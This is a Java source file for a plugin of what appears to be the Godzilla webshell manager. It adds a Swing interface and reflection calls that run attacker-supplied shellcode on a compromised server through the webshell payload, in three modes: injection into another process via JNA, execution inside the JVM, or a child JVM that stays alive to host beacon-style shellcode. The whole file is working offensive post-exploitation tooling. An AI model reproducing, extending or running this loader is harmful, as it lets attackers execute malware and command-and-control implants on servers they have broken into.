package shells.plugins.java;

import core.annotation.PluginAnnotation;
import core.shell.ShellEntity;
import core.ui.ShellManage;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.FlowLayout;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.io.InputStream;
import java.lang.reflect.Method;
import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JPanel;
import shells.plugins.generic.ShellcodeLoaderCompat;
import util.Log;
import util.functions;
import util.http.ReqParameter;

@PluginAnnotation(
        payloadName = "JavaDynamicPayload",
        Name = "ShellcodeLoader",
        DisplayName = "内存加载"
)
public class ShellcodeLoader extends shells.plugins.generic.ShellcodeLoader {
    private static final String CLASS_NAME = "plugin.ShellcodeLoader";
    private static final String MODE_JNA = "注入进程 (JNA)";
    private static final String MODE_JVM = "JVM 进程内 (无子进程)";
    private static final String MODE_CHILD = "JVM 子进程 (隔离)";

    private JarLoader jarLoader;
    private boolean loadJar = false;
    private JComboBox modeComboBox;
    private JCheckBox keepChildBox;
    private byte[] childRunnerJar;

    public ShellcodeLoader() {
    }

    private boolean loadJar(byte[] jar) {
        if (this.loadJar) {
            return this.loadJar;
        }
        if (this.jarLoader == null) {
            try {
                ShellManage frame = this.shellEntity != null ? this.shellEntity.getFrame() : null;
                if (frame != null) {
                    this.jarLoader = (JarLoader) frame.getPlugin("JarLoader");
                }
            } catch (Exception e) {
                Log.error(e);
            }
            if (this.jarLoader == null && this.shellEntity != null) {
                try {
                    JarLoader jl = new JarLoader();
                    jl.init(this.shellEntity);
                    this.jarLoader = jl;
                } catch (Exception e) {
                    Log.error(e);
                    GOptionPane.showMessageDialog(this.shellEntity.getFrame(), "no find plugin JarLoader!");
                    return false;
                }
            }
        }
        if (this.jarLoader == null) {
            return false;
        }
        this.loadJar = this.jarLoader.hasClass("jna.sun.jna.platform.godzilla.AsmCodeLoad");
        if (!this.loadJar) {
            this.loadJar = this.jarLoader.loadJar(jar);
        }
        return this.loadJar;
    }

    @Override
    public boolean load() {
        if (!this.loadState) {
            if (this.payload == null) {
                return false;
            }
            try {
                byte[] data;
                try (InputStream is = this.getClass().getResourceAsStream("assets/ShellcodeLoader.classs")) {
                    if (is == null) {
                        Log.error("missing asset: assets/ShellcodeLoader.classs");
                        return false;
                    }
                    data = functions.readInputStream(is);
                }
                byte[] jar;
                try (InputStream is = this.getClass().getResourceAsStream("assets/GodzillaJna.jar")) {
                    if (is == null) {
                        Log.error("missing asset: assets/GodzillaJna.jar");
                        return false;
                    }
                    jar = functions.readInputStream(is);
                }
                if (this.loadJar(jar)) {
                    Log.log(String.format("LoadJar : %s", Boolean.TRUE));
                    this.loadState = this.payload.include(CLASS_NAME, data);
                } else {
                    Log.error("ShellcodeLoader: loadJar(GodzillaJna.jar) failed");
                }
            } catch (Exception e) {
                Log.error(e);
                GOptionPane.showMessageDialog(this.corePanel, e.getMessage(), "提示", 2);
            }
        }
        return this.loadState;
    }

    @Override
    public String getClassName() {
        return CLASS_NAME;
    }

    @Override
    public byte[] runShellcode(ReqParameter reqParameter, String commandLine, byte[] shellcode, int readWaitTime) {
        return ShellcodeLoaderCompat.runShellcode(
                this, this.shellEntity, this.payload, reqParameter, commandLine, shellcode, readWaitTime);
    }

    @Override
    public void init(ShellEntity shellEntity) {
        super.init(shellEntity);
        if (this.shellcodeLoaderPanel == null) {
            return;
        }
        this.modeComboBox = new JComboBox(new Object[]{MODE_JNA, MODE_JVM, MODE_CHILD});
        this.keepChildBox = new JCheckBox("保持运行");
        this.keepChildBox.setToolTipText("子进程执行完 payload 后保持存活（beacon 类 shellcode）");

        this.shellcodeLoaderPanel.removeAll();
        this.shellcodeLoaderPanel.setLayout(new BorderLayout());
        JPanel topPanel = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
        topPanel.add(this.excuteFileLabel);
        topPanel.add(this.excuteFileTextField);
        topPanel.add(this.archLabel);
        topPanel.add(new JLabel("加载方式:"));
        topPanel.add(this.modeComboBox);
        topPanel.add(this.keepChildBox);
        topPanel.add(this.loadButton);
        topPanel.add(this.runButton);
        this.shellcodeLoaderPanel.add(topPanel, "North");
        this.shellcodeLoaderPanel.add(this.shellcodeTextScrollPane, "Center");

        for (ActionListener al : this.loadButton.getActionListeners()) {
            this.loadButton.removeActionListener(al);
        }
        for (ActionListener al : this.runButton.getActionListeners()) {
            this.runButton.removeActionListener(al);
        }
        this.loadButton.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                ShellcodeLoader.this.onLoad();
            }
        });
        this.runButton.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                ShellcodeLoader.this.onRun();
            }
        });
        this.modeComboBox.addActionListener(new ActionListener() {
            @Override
            public void actionPerformed(ActionEvent e) {
                ShellcodeLoader.this.updateMode();
            }
        });
        this.updateMode();
    }

    private boolean isJvmMode() {
        return this.modeComboBox != null && MODE_JVM.equals(this.modeComboBox.getSelectedItem());
    }

    private boolean isChildMode() {
        return this.modeComboBox != null && MODE_CHILD.equals(this.modeComboBox.getSelectedItem());
    }

    private void updateMode() {
        boolean jvmOrChild = isJvmMode() || isChildMode();
        boolean child = isChildMode();
        this.excuteFileLabel.setEnabled(!jvmOrChild);
        this.excuteFileTextField.setEnabled(!jvmOrChild);
        this.archLabel.setEnabled(!jvmOrChild);
        this.loadButton.setEnabled(!jvmOrChild);
        this.runButton.setEnabled(true);
        if (this.keepChildBox != null) {
            this.keepChildBox.setEnabled(child);
            if (!child) {
                this.keepChildBox.setSelected(false);
            }
        }
    }

    private void onLoad() {
        if (isJvmMode() || isChildMode()) {
            GOptionPane.showMessageDialog(this.corePanel, "该模式无需 Load，直接点 Run 执行 shellcode", "提示", 1);
            return;
        }
        invokeSuper("loadButtonClick");
    }

    private void onRun() {
        if (!isJvmMode() && !isChildMode()) {
            invokeSuper("runButtonClick");
            return;
        }
        String hex = this.shellcodeTextArea.getText().trim();
        if (hex.length() == 0) {
            GOptionPane.showMessageDialog(this.corePanel, "shellcodeHex 为空", "提示", 2);
            return;
        }
        try {
            if (isChildMode()) {
                runChild(hex);
                return;
            }
            Method m = this.payload.getClass().getMethod("jvmShellcode", String.class, boolean.class, boolean.class);
            Object r = m.invoke(this.payload, hex, Boolean.FALSE, Boolean.TRUE);
            String msg = r == null ? "(无输出)" : r.toString();
            Log.log(msg);
            GOptionPane.showMessageDialog(this.corePanel, msg, "提示", 1);
        } catch (NoSuchMethodException e) {
            GOptionPane.showMessageDialog(this.corePanel, "当前 payload 不支持此加载方式（需 JavaAShell）", "提示", 2);
        } catch (Throwable t) {
            Log.error(t);
            GOptionPane.showMessageDialog(this.corePanel, String.valueOf(t), "提示", 2);
        }
    }

    private void runChild(String hex) throws Exception {
        if (this.childRunnerJar == null) {
            try (InputStream is = this.getClass().getResourceAsStream("assets/childrunner.jar")) {
                if (is == null) {
                    throw new IllegalStateException("缺少插件资源 assets/childrunner.jar");
                }
                this.childRunnerJar = functions.readInputStream(is);
            }
        }
        Method m = this.payload.getClass().getMethod("jvmShellcodeChild", String.class, byte[].class, boolean.class, boolean.class);
        Object r = m.invoke(this.payload, hex, this.childRunnerJar, Boolean.FALSE, Boolean.valueOf(this.keepChildBox.isSelected()));
        String msg = r == null ? "(无输出)" : r.toString();
        Log.log(msg);
        GOptionPane.showMessageDialog(this.corePanel, msg, "提示", 1);
    }

    private void invokeSuper(String methodName) {
        try {
            Method m = shells.plugins.generic.ShellcodeLoader.class.getDeclaredMethod(methodName, ActionEvent.class);
            m.setAccessible(true);
            m.invoke(this, new ActionEvent(this.corePanel, ActionEvent.ACTION_PERFORMED, methodName));
        } catch (Throwable t) {
            Log.error(t);
            GOptionPane.showMessageDialog(this.corePanel, String.valueOf(t), "提示", 2);
        }
    }
}
